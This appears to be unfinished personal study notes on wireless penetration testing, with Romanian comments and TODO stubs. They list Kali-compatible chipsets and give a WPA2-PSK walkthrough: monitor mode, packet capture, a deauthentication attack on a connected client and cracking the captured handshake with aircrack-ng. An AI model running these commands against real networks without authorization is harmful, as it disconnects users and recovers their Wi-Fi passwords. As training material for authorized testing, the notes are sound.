## Wireless Penetration Testing Overview:

`WPA2 PSK`              -#TODO

`WPA2 Enterprise`       -#TODO
#aici am ramas

Most Popular Kali Linux Pen Testing Wireless Chipsets
        Atheros AR9271
        Ralink RT3070
        Ralink RT3572
        Ralink RT5572
        Realtek RTL8812AU
        Ralink RT5370N
![README-2025-12-09-14-05-40.png](../../../src/img/README-2025-12-09-14-05-40.png)

### WPA PS2 Exploit Walkthrough:

```bash
iwconfig
airmon-ng check kill
airmon-ng start wlan0
iwconfig
airodump-ng wlan0mon #de aici o sa avem nevoie de ceva date ca CHANNEL  BSSID  ESSID 
airodump-ng -c <CHANNEL> --bssid <BSSID> -w capture.file wlan0mon #aici putem vedea clientii care sunt connectati <MAC addresa lor>
#DEATHORIZATION ATTACK 
aireplay-ng -0 1 -a <BSSID> -c <USRE_MAC> wlan0mon
```
Crack:
```bash
aircrack-ng -w wordlist.txt -b <BSSID> capture.file
```